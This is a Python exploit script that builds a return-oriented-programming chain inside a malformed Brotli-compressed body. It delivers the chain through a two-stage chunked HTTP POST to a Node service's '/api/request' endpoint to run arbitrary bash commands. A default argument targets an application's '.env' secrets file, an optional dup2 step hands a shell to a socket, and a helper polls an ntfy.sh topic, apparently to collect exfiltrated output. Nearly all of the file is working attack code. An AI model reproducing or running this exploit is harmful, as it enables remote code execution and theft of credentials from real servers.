#!/usr/bin/env python3
import sys,os,time,struct,socket,urllib.request,json
sys.path.insert(0,'/tmp/moonlab')
from node2shell_lab import malformed_brotli
INITIAL_POS=0x3d1ef7c0; RAW_SRC=0x3df
BSS=0x6b74fe0
POP_RAX=0xe81d9b; POP_RSI=0xf9522e; POP_RDX=0xeebde2; POP_RDI=0x1201233
SUB_RAX_RDX=0x1495d5d; STORE_RAX=0x10f2b1e; POP_R14=0x32d1abe
DUP2=0xe386e0; EXECVP_SITE=0x1d41eff; POP_RAX_ADJ=0x1416190; PIVOT=0x228f8b8
OFF_C=0x070; OFF_CMD=0x080
NTFY_TOPIC='xwc-nsuypdkazk'

def build_for_pos(pos, cmd, dup2=None, envfile='/home/X-Wealth-Bakend/.env'):
    delta_mod=(pos-INITIAL_POS)&1023
    src=(RAW_SRC+delta_mod)%1024
    path_off=src-0x160
    if path_off<0x100 or path_off+0x140>1024: raise ValueError('bad path_off '+hex(path_off)+' src '+hex(src))
    chain_off=path_off+0x30
    prefix=bytearray(1031)
    p=b'/bin/bash\0'; cstr=b'-c\0'; cb=cmd.encode()+b'\0'
    assert OFF_CMD+len(cb)<=path_off, (OFF_CMD,len(cb),path_off)
    prefix[path_off:path_off+len(p)]=p
    prefix[OFF_C:OFF_C+len(cstr)]=cstr
    prefix[OFF_CMD:OFF_CMD+len(cb)]=cb
    chain=[POP_RSI,BSS+8,STORE_RAX,
           POP_RSI,BSS+0x18,STORE_RAX,
           POP_RAX_ADJ,POP_RDX,path_off-OFF_C,SUB_RAX_RDX,
           POP_RSI,BSS+0x20,STORE_RAX,
           POP_RAX_ADJ,POP_RDX,path_off-OFF_CMD,SUB_RAX_RDX,
           POP_RSI,BSS+0x28,STORE_RAX,
           POP_RAX,0,POP_RSI,BSS+0x30,STORE_RAX,
           POP_RAX,BSS+0x18,POP_RSI,BSS+0x10,STORE_RAX,
           POP_R14,BSS]
    if dup2 is not None: chain += [POP_RDI,dup2,POP_RSI,1,DUP2]
    chain += [EXECVP_SITE]
    if chain_off+8*len(chain)>src: raise ValueError('chain overflow src=%#x end=%#x'%(src,chain_off+8*len(chain)))
    struct.pack_into('<'+'Q'*len(chain),prefix,chain_off,*chain)
    struct.pack_into('<QQ',prefix,src,POP_RAX_ADJ,PIVOT)
    return malformed_brotli(bytes(prefix),0xFFFFFF,0,184,10)+b'\0'*3

def stage2(pos):
    b=bytearray(256); b[7]=8; struct.pack_into('<iII',b,15,pos,0x7fffffff,0x7fffffff); return bytes(b)
def chunk(d): return f'{len(d):x}\r\n'.encode()+d+b'\r\n'

def send_two(first, pos, host='127.0.0.1', port=3000, path='/api/request', delay=0.5, timeout=5):
    s=socket.create_connection((host,port),timeout=timeout); s.settimeout(timeout)
    req=(f'POST {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/140.0\r\n'
         'Content-Type: application/json\r\nContent-Encoding: br\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n').encode()
    s.sendall(req+chunk(first)); time.sleep(delay)
    try: s.sendall(chunk(stage2(pos))+b'0\r\n\r\n')
    except OSError: pass
    data=b''
    try:
        while True:
            p=s.recv(4096)
            if not p: break
            data+=p
            if len(data)>100000: break
    except Exception: pass
    s.close(); return data

def health(host='127.0.0.1',port=3000,timeout=2):
    try:
        r=urllib.request.urlopen(urllib.request.Request(f'http://{host}:{port}/',headers={'User-Agent':'Mozilla/5.0 Chrome/140'}),timeout=timeout)
        b=r.read(100); return r.status==200
    except Exception: return False

def ntfy_msgs(topic=NTFY_TOPIC):
    try:
        d=urllib.request.urlopen(f'https://ntfy.sh/{topic}/json?poll=1',timeout=10).read().decode('utf8','replace')
        return [json.loads(l) for l in d.splitlines() if l.strip()]
    except Exception as e:
        return []
